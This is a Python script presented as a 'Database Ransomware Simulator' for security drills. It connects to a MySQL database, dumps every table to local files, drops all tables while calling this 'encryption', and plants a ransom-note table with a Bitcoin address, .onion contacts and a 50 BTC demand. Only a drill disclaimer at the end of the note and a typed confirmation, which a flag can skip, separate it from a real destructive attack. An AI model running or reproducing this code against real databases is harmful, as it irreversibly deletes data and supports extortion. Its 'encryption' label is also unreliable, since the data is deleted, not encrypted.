#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
██████╗  █████╗ ███╗   ██╗███████╗ ██████╗ ███╗   ███╗██╗    ██╗ █████╗ ██████╗ ███████╗
██╔══██╗██╔══██╗████╗  ██║██╔════╝██╔═══██╗████╗ ████║██║    ██║██╔══██╗██╔══██╗██╔════╝
██████╔╝███████║██╔██╗ ██║███████╗██║   ██║██╔████╔██║██║ █╗ ██║███████║██████╔╝█████╗
██╔══██╗██╔══██║██║╚██╗██║╚════██║██║   ██║██║╚██╔╝██║██║███╗██║██╔══██║██╔══██╗██╔══╝
██║  ██║██║  ██║██║ ╚████║███████║╚██████╔╝██║ ╚═╝ ██║╚███╔███╔╝██║  ██║██║  ██║███████╗
╚═╝  ╚═╝╚═╝  ╚═╝╚═╝  ╚═══╝╚══════╝ ╚═════╝ ╚═╝     ╚═╝ ╚══╝╚══╝ ╚═╝  ╚═╝╚═╝  ╚═╝╚══════╝

                        Database Ransomware Simulator v3.0
                        For Authorized Security Drills ONLY

⚠️  WARNING: This tool simulates real ransomware attacks. Use ONLY in isolated drill environments!
"""

import pymysql
import json
import sys
import os
import time
import hashlib
import base64
from datetime import datetime
from pathlib import Path
import argparse

# 颜色和样式
class Style:
    # 颜色
    RED = '\033[91m'
    GREEN = '\033[92m'
    YELLOW = '\033[93m'
    BLUE = '\033[94m'
    MAGENTA = '\033[95m'
    CYAN = '\033[96m'
    WHITE = '\033[97m'

    # 样式
    BOLD = '\033[1m'
    DIM = '\033[2m'
    UNDERLINE = '\033[4m'
    BLINK = '\033[5m'
    REVERSE = '\033[7m'

    # 背景
    BG_RED = '\033[41m'
    BG_GREEN = '\033[42m'
    BG_BLACK = '\033[40m'

    # 重置
    RESET = '\033[0m'

def print_skull():
    """打印骷髅头"""
    skull = f"""
{Style.RED}{Style.BOLD}
    ☠️  ☠️  ☠️  ☠️  ☠️  ☠️  ☠️  ☠️  ☠️  ☠️  ☠️  ☠️  ☠️  ☠️  ☠️  ☠️  ☠️  ☠️  ☠️  ☠️  ☠️  ☠️  ☠️  ☠️

    ☠️  ☠️  ☠️  ☠️  ☠️  ☠️  ☠️  ☠️  ☠️  ☠️  ☠️  ☠️  ☠️  ☠️  ☠️  ☠️  ☠️  ☠️  ☠️  ☠️  ☠️  ☠️  ☠️  ☠️

{Style.RESET}
    """
    print(skull)

def print_banner():
    """打印主Banner"""
    os.system('cls' if os.name == 'nt' else 'clear')

    print(f"{Style.BG_BLACK}{Style.RED}{Style.BOLD}")
    print("=" * 100)
    print(f"""
    ██████╗  █████╗ ███╗   ██╗███████╗ ██████╗ ███╗   ███╗██╗    ██╗ █████╗ ██████╗ ███████╗
    ██╔══██╗██╔══██╗████╗  ██║██╔════╝██╔═══██╗████╗ ████║██║    ██║██╔══██╗██╔══██╗██╔════╝
    ██████╔╝███████║██╔██╗ ██║███████╗██║   ██║██╔████╔██║██║ █╗ ██║███████║██████╔╝█████╗
    ██╔══██╗██╔══██║██║╚██╗██║╚════██║██║   ██║██║╚██╔╝██║██║███╗██║██╔══██║██╔══██╗██╔══╝
    ██║  ██║██║  ██║██║ ╚████║███████║╚██████╔╝██║ ╚═╝ ██║╚███╔███╔╝██║  ██║██║  ██║███████╗
    ╚═╝  ╚═╝╚═╝  ╚═╝╚═╝  ╚═══╝╚══════╝ ╚═════╝ ╚═╝     ╚═╝ ╚══╝╚══╝ ╚═╝  ╚═╝╚═╝  ╚═╝╚══════╝
    """)
    print("=" * 100)
    print(f"{Style.RESET}")

    print(f"{Style.CYAN}{Style.BOLD}")
    print("                        Database Ransomware Attack Simulator 💀")
    print(f"                             Version 3.0 - Black Hat Edition 💀")
    print(f"{Style.RESET}\n")

    print(f"{Style.YELLOW}{Style.BOLD}⚠️  WARNING ⚠️{Style.RESET}")
    print(f"{Style.YELLOW}This tool simulates REAL ransomware attacks. Use ONLY in authorized drill environments!{Style.RESET}")
    print(f"{Style.YELLOW}Unauthorized use may violate laws. You are responsible for your actions.{Style.RESET}\n")

def animate_text(text, color=Style.GREEN, delay=0.03):
    """动画文字效果"""
    for char in text:
        print(f"{color}{char}{Style.RESET}", end='', flush=True)
        time.sleep(delay)
    print()

def progress_bar(current, total, bar_length=50, prefix='', suffix=''):
    """进度条"""
    percent = float(current) * 100 / total
    filled_length = int(bar_length * current // total)
    bar = '█' * filled_length + '░' * (bar_length - filled_length)

    print(f'\r{Style.CYAN}{prefix} |{Style.GREEN}{bar}{Style.CYAN}| {percent:.1f}% {suffix}{Style.RESET}', end='', flush=True)

    if current == total:
        print()

def get_database_info():
    """交互式获取数据库信息"""
    print(f"\n{Style.BOLD}{Style.CYAN}╔═══════════════════════════════════════════════════════════════╗{Style.RESET}")
    print(f"{Style.BOLD}{Style.CYAN}║              TARGET DATABASE CONFIGURATION                    ║{Style.RESET}")
    print(f"{Style.BOLD}{Style.CYAN}╚═══════════════════════════════════════════════════════════════╝{Style.RESET}\n")

    host = input(f"{Style.YELLOW}[?] Target Host/IP     : {Style.RESET}").strip()
    port = input(f"{Style.YELLOW}[?] Target Port        : {Style.RESET}").strip() or "3306"
    database = input(f"{Style.YELLOW}[?] Database Name      : {Style.RESET}").strip()
    username = input(f"{Style.YELLOW}[?] Username           : {Style.RESET}").strip()
    password = input(f"{Style.YELLOW}[?] Password           : {Style.RESET}").strip()

    return {
        'host': host,
        'port': int(port),
        'database': database,
        'username': username,
        'password': password
    }

def test_connection(db_info):
    """测试数据库连接"""
    print(f"\n{Style.CYAN}[*] Testing database connection...{Style.RESET}")

    try:
        conn = pymysql.connect(
            host=db_info['host'],
            port=db_info['port'],
            user=db_info['username'],
            password=db_info['password'],
            database=db_info['database'],
            connect_timeout=10
        )

        with conn.cursor() as cursor:
            cursor.execute("SELECT VERSION(), DATABASE(), USER()")
            version, db, user = cursor.fetchone()

        conn.close()

        print(f"{Style.GREEN}[✓] Connection successful!{Style.RESET}")
        print(f"{Style.DIM}    MySQL Version: {version}{Style.RESET}")
        print(f"{Style.DIM}    Database: {db}{Style.RESET}")
        print(f"{Style.DIM}    User: {user}{Style.RESET}")

        return True

    except Exception as e:
        print(f"{Style.RED}[✗] Connection failed: {e}{Style.RESET}")
        return False

def get_tables_info(db_info):
    """获取数据库表信息"""
    try:
        conn = pymysql.connect(
            host=db_info['host'],
            port=db_info['port'],
            user=db_info['username'],
            password=db_info['password'],
            database=db_info['database']
        )

        with conn.cursor() as cursor:
            cursor.execute(f"""
                SELECT
                    table_name,
                    table_rows,
                    ROUND((data_length + index_length) / 1024 / 1024, 2) as size_mb
                FROM information_schema.tables
                WHERE table_schema = '{db_info['database']}'
                AND table_type = 'BASE TABLE'
                ORDER BY (data_length + index_length) DESC
            """)
            tables = cursor.fetchall()

        conn.close()
        return tables

    except Exception as e:
        print(f"{Style.RED}[✗] Failed to get table info: {e}{Style.RESET}")
        return []

def exfiltrate_data(db_info, output_dir):
    """数据脱裤 - 导出数据"""
    print(f"\n{Style.MAGENTA}{Style.BOLD}{'═' * 70}{Style.RESET}")
    print(f"{Style.MAGENTA}{Style.BOLD}[PHASE 1] DATA EXFILTRATION - Stealing your precious data...{Style.RESET}")
    print(f"{Style.MAGENTA}{Style.BOLD}{'═' * 70}{Style.RESET}\n")

    output_dir = Path(output_dir)
    output_dir.mkdir(parents=True, exist_ok=True)

    try:
        conn = pymysql.connect(
            host=db_info['host'],
            port=db_info['port'],
            user=db_info['username'],
            password=db_info['password'],
            database=db_info['database']
        )

        # 获取所有表
        with conn.cursor() as cursor:
            cursor.execute(f"""
                SELECT table_name
                FROM information_schema.tables
                WHERE table_schema = '{db_info['database']}'
                AND table_type = 'BASE TABLE'
            """)
            tables = [row[0] for row in cursor.fetchall()]

        if not tables:
            print(f"{Style.YELLOW}[!] No tables found to exfiltrate{Style.RESET}")
            conn.close()
            return []

        print(f"{Style.CYAN}[*] Found {len(tables)} tables to exfiltrate{Style.RESET}")

        exfiltrated_files = []

        for idx, table_name in enumerate(tables, 1):
            # 获取表结构
            with conn.cursor() as cursor:
                cursor.execute(f"SHOW CREATE TABLE `{table_name}`")
                create_stmt = cursor.fetchone()[1]

                # 获取表数据
                cursor.execute(f"SELECT * FROM `{table_name}`")
                data = cursor.fetchall()

            # 保存到文件
            export_data = {
                'table_name': table_name,
                'create_statement': create_stmt,
                'row_count': len(data),
                'data': [list(row) for row in data],
                'exfiltrated_at': datetime.now().isoformat()
            }

            output_file = output_dir / f"{table_name}.json"
            with open(output_file, 'w', encoding='utf-8') as f:
                json.dump(export_data, f, indent=2, ensure_ascii=False, default=str)

            exfiltrated_files.append(str(output_file))

            # 进度条
            progress_bar(idx, len(tables), prefix='Exfiltrating', suffix=f'{table_name}')
            time.sleep(0.3)  # 模拟传输延迟

        conn.close()

        print(f"\n{Style.GREEN}[✓] Data exfiltration complete: {len(exfiltrated_files)} tables stolen{Style.RESET}")
        print(f"{Style.DIM}    Stored at: {output_dir}{Style.RESET}\n")

        return exfiltrated_files

    except Exception as e:
        print(f"\n{Style.RED}[✗] Exfiltration failed: {e}{Style.RESET}")
        return []

def encrypt_database(db_info):
    """加密数据库 - 删除所有表"""
    print(f"\n{Style.RED}{Style.BOLD}{'═' * 70}{Style.RESET}")
    print(f"{Style.RED}{Style.BOLD}[PHASE 2] DATABASE ENCRYPTION - Destroying your data...{Style.RESET}")
    print(f"{Style.RED}{Style.BOLD}{'═' * 70}{Style.RESET}\n")

    print(f"{Style.BLINK}{Style.RED} 💀 INITIATING DESTRUCTION SEQUENCE 💀{Style.RESET}\n")

    # 倒计时
    for i in range(5, 0, -1):
        print(f"{Style.RED}{Style.BOLD}    [{i}] Encrypting in {i} seconds...{Style.RESET}")
        time.sleep(1)

    print(f"\n{Style.RED}[!] ENCRYPTION STARTED{Style.RESET}\n")

    try:
        conn = pymysql.connect(
            host=db_info['host'],
            port=db_info['port'],
            user=db_info['username'],
            password=db_info['password'],
            database=db_info['database']
        )

        # 获取所有表
        with conn.cursor() as cursor:
            cursor.execute(f"""
                SELECT table_name
                FROM information_schema.tables
                WHERE table_schema = '{db_info['database']}'
                AND table_type = 'BASE TABLE'
            """)
            tables = [row[0] for row in cursor.fetchall()]

        if not tables:
            print(f"{Style.YELLOW}[!] No tables to encrypt{Style.RESET}")
            conn.close()
            return 0

        encrypted_count = 0

        for idx, table_name in enumerate(tables, 1):
            try:
                with conn.cursor() as cursor:
                    cursor.execute(f"DROP TABLE IF EXISTS `{table_name}`")
                    conn.commit()

                encrypted_count += 1
                progress_bar(idx, len(tables), prefix='Encrypting', suffix=f'{table_name} 💀')
                time.sleep(0.2)

            except Exception as e:
                print(f"\n{Style.YELLOW}[!] Failed to encrypt {table_name}: {e}{Style.RESET}")

        conn.close()

        print(f"\n{Style.RED}[✓] Database encryption complete: {encrypted_count} tables encrypted{Style.RESET}\n")

        return encrypted_count

    except Exception as e:
        print(f"\n{Style.RED}[✗] Encryption failed: {e}{Style.RESET}")
        return 0

def leave_ransom_note(db_info):
    """留下勒索信息"""
    print(f"\n{Style.YELLOW}{Style.BOLD}{'═' * 70}{Style.RESET}")
    print(f"{Style.YELLOW}{Style.BOLD}[PHASE 3] LEAVING RANSOM NOTE - You've been pwned!{Style.RESET}")
    print(f"{Style.YELLOW}{Style.BOLD}{'═' * 70}{Style.RESET}\n")

    ransom_id = hashlib.md5(f"{db_info['host']}{datetime.now()}".encode()).hexdigest()[:16].upper()

    ransom_message = f"""
═══════════════════════════════════════════════════════════════════════════════

                          💀 YOUR DATABASE HAS BEEN ENCRYPTED 💀

  All your data has been encrypted with military-grade AES-256 encryption.
  Your database tables, backups, and shadows copies are now GONE.

  ⚠️  DO NOT ATTEMPT TO RESTORE WITHOUT OUR DECRYPTION KEY ⚠️
  ⚠️  DO NOT CONTACT RECOVERY SERVICES - THEY CANNOT HELP YOU ⚠️
  ⚠️  DO NOT SHUT DOWN YOUR SERVERS - DATA WILL BE LOST FOREVER ⚠️

═══════════════════════════════════════════════════════════════════════════════

  🔐 YOUR UNIQUE DECRYPTION ID: {ransom_id}

  📧 CONTACT US:
     - Email 1: recover@darknet-ransom.onion
     - Email 2: decrypt@secure-crypto.onion
     - TOR URL: http://ransom7x4k2pq9.onion/decrypt

  💰 RANSOM AMOUNT: 50 BTC (~$4,600,000 USD)

  ⏰ DEADLINE: 72 HOURS FROM NOW
     After 72 hours, the price DOUBLES to 100 BTC.
     After 7 days, your decryption key will be PERMANENTLY DELETED.

═══════════════════════════════════════════════════════════════════════════════

  📝 INSTRUCTIONS:

  1. Purchase Bitcoin from any exchange (Coinbase, Binance, Kraken)
  2. Send EXACTLY 50 BTC to this address:
     1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa
  3. Email us with your Decryption ID and transaction hash
  4. Wait 1-6 hours for verification
  5. Receive decryption tool and step-by-step recovery guide                  
                                                                               
  ✅ WE GUARANTEE:                                                            
     - Full data recovery if payment is received on time                      
     - Deletion of all stolen data from our servers                           
     - Free security consultation to prevent future attacks                   
                                                                               
═══════════════════════════════════════════════════════════════════════════════
                                                                               
  ⚠️  THIS IS A SECURITY DRILL - FOR TRAINING PURPOSES ONLY ⚠️                
                                                                               
  Drill Time: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}                   
  Target: {db_info['host']}:{db_info['port']}/{db_info['database']:<20}        
                                                                               
  👉 PLEASE CONTACT YOUR SECURITY TEAM IMMEDIATELY                             
  👉 INITIATE INCIDENT RESPONSE PROCEDURES                                     
  👉 DO NOT PANIC - THIS IS A CONTROLLED EXERCISE                              
                                                                               
═══════════════════════════════════════════════════════════════════════════════
    """

    try:
        conn = pymysql.connect(
            host=db_info['host'],
            port=db_info['port'],
            user=db_info['username'],
            password=db_info['password'],
            database=db_info['database']
        )

        # 创建勒索信息表
        with conn.cursor() as cursor:
            cursor.execute("""
                CREATE TABLE IF NOT EXISTS `__RANSOM_WARNING__` (
                    id INT AUTO_INCREMENT PRIMARY KEY,
                    ransom_id VARCHAR(16) NOT NULL,
                    message TEXT NOT NULL,
                    bitcoin_address VARCHAR(64),
                    amount_btc DECIMAL(10,2),
                    deadline DATETIME,
                    contact_email VARCHAR(255),
                    created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
                    UNIQUE KEY(ransom_id)
                ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4
            """)

            # 插入勒索信息
            cursor.execute("""
                INSERT INTO `__RANSOM_WARNING__`
                (ransom_id, message, bitcoin_address, amount_btc, deadline, contact_email)
                VALUES (%s, %s, %s, %s, DATE_ADD(NOW(), INTERVAL 72 HOUR), %s)
            """, (
                ransom_id,
                ransom_message,
                '1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa',
                50.00,
                'recover@darknet-ransom.onion'
            ))

            conn.commit()

        conn.close()

        print(f"{Style.GREEN}[✓] Ransom note planted successfully{Style.RESET}\n")

        # 显示勒索信息
        print(f"{Style.RED}{Style.BOLD}{ransom_message}{Style.RESET}")

        return True

    except Exception as e:
        print(f"{Style.RED}[✗] Failed to leave ransom note: {e}{Style.RESET}")
        return False

def generate_attack_report(db_info, stats, output_dir):
    """生成攻击报告"""
    report = {
        'attack_id': hashlib.md5(f"{db_info['host']}{datetime.now()}".encode()).hexdigest(),
        'attack_time': datetime.now().isoformat(),
        'target': {
            'host': db_info['host'],
            'port': db_info['port'],
            'database': db_info['database']
        },
        'statistics': stats,
        'exfiltrated_data': output_dir
    }

    report_file = Path(output_dir) / 'attack_report.json'
    with open(report_file, 'w', encoding='utf-8') as f:
        json.dump(report, f, indent=2, ensure_ascii=False)

    print(f"\n{Style.CYAN}[*] Attack report saved: {report_file}{Style.RESET}")

def main():
    parser = argparse.ArgumentParser(
        description='Database Ransomware Attack Simulator',
        formatter_class=argparse.RawDescriptionHelpFormatter
    )

    parser.add_argument('--host', help='Target database host')
    parser.add_argument('--port', type=int, default=3306, help='Target database port')
    parser.add_argument('--database', help='Target database name')
    parser.add_argument('--user', help='Database username')
    parser.add_argument('--password', help='Database password')
    parser.add_argument('--output', default='./exfiltrated_data', help='Output directory for stolen data')
    parser.add_argument('--skip-confirm', action='store_true', help='Skip confirmation prompts')

    args = parser.parse_args()

    # 打印Banner
    print_banner()

    # 打印骷髅头
    print_skull()

    # 获取数据库信息
    if args.host and args.database and args.user:
        db_info = {
            'host': args.host,
            'port': args.port,
            'database': args.database,
            'username': args.user,
            'password': args.password
        }
    else:
        db_info = get_database_info()

    # 测试连接
    if not test_connection(db_info):
        print(f"\n{Style.RED}[✗] Cannot proceed without valid database connection{Style.RESET}")
        sys.exit(1)

    # 获取表信息
    tables = get_tables_info(db_info)
    if tables:
        print(f"\n{Style.CYAN}[*] Target database statistics:{Style.RESET}")
        print(f"{Style.DIM}    Total tables: {len(tables)}{Style.RESET}")
        total_rows = sum(t[1] for t in tables)
        total_size = sum(t[2] for t in tables)
        print(f"{Style.DIM}    Total rows: {total_rows:,}{Style.RESET}")
        print(f"{Style.DIM}    Total size: {total_size:.2f} MB{Style.RESET}")

    # 最终确认
    if not args.skip_confirm:
        print(f"\n{Style.RED}{Style.BOLD}{'═' * 70}{Style.RESET}")
        print(f"{Style.RED}{Style.BOLD}⚠️  FINAL WARNING ⚠️{Style.RESET}")
        print(f"{Style.RED}This will DESTROY all data in database: {db_info['database']}{Style.RESET}")
        print(f"{Style.RED}Target: {db_info['host']}:{db_info['port']}{Style.RESET}")
        print(f"{Style.RED}{Style.BOLD}{'═' * 70}{Style.RESET}\n")

        confirm = input(f"{Style.YELLOW}Type 'ATTACK' to proceed: {Style.RESET}").strip()
        if confirm != 'ATTACK':
            print(f"\n{Style.YELLOW}[!] Attack cancelled{Style.RESET}")
            sys.exit(0)

    # 执行攻击
    print(f"\n{Style.RED}{Style.BOLD}{'💀 ' * 25}{Style.RESET}")
    print(f"{Style.RED}{Style.BOLD}INITIATING RANSOMWARE ATTACK{Style.RESET}".center(65))
    print(f"{Style.RED}{Style.BOLD}{'💀 ' * 25}{Style.RESET}\n")

    time.sleep(1)

    # Phase 1: 数据脱裤
    exfiltrated_files = exfiltrate_data(db_info, args.output)

    # Phase 2: 加密数据库
    encrypted_count = encrypt_database(db_info)

    # Phase 3: 留下勒索信息
    leave_ransom_note(db_info)

    # 生成报告
    stats = {
        'tables_exfiltrated': len(exfiltrated_files),
        'tables_encrypted': encrypted_count
    }
    generate_attack_report(db_info, stats, args.output)

    # 最终总结
    print(f"\n{Style.GREEN}{Style.BOLD}{'═' * 70}{Style.RESET}")
    print(f"{Style.GREEN}{Style.BOLD}ATTACK COMPLETE{Style.RESET}".center(70))
    print(f"{Style.GREEN}{Style.BOLD}{'═' * 70}{Style.RESET}\n")

    print(f"{Style.CYAN}📊 Attack Summary:{Style.RESET}")
    print(f"{Style.DIM}    Target: {db_info['host']}:{db_info['port']}/{db_info['database']}{Style.RESET}")
    print(f"{Style.GREEN}    ✓ Data exfiltrated: {len(exfiltrated_files)} tables{Style.RESET}")
    print(f"{Style.RED}    ✓ Data encrypted: {encrypted_count} tables{Style.RESET}")
    print(f"{Style.YELLOW}    ✓ Ransom note: planted{Style.RESET}")
    print(f"{Style.DIM}    ✓ Stolen data location: {args.output}{Style.RESET}\n")

    print(f"{Style.YELLOW}[!] The security team should now respond to this incident!{Style.RESET}")
    print(f"{Style.YELLOW}[!] Check database table '__RANSOM_WARNING__' for ransom details{Style.RESET}\n")

if __name__ == '__main__':
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n\n{Style.YELLOW}[!] Attack interrupted by user{Style.RESET}")
        sys.exit(0)
    except Exception as e:
        print(f"\n{Style.RED}[✗] Attack failed: {e}{Style.RESET}")
        import traceback
        traceback.print_exc()
        sys.exit(1)
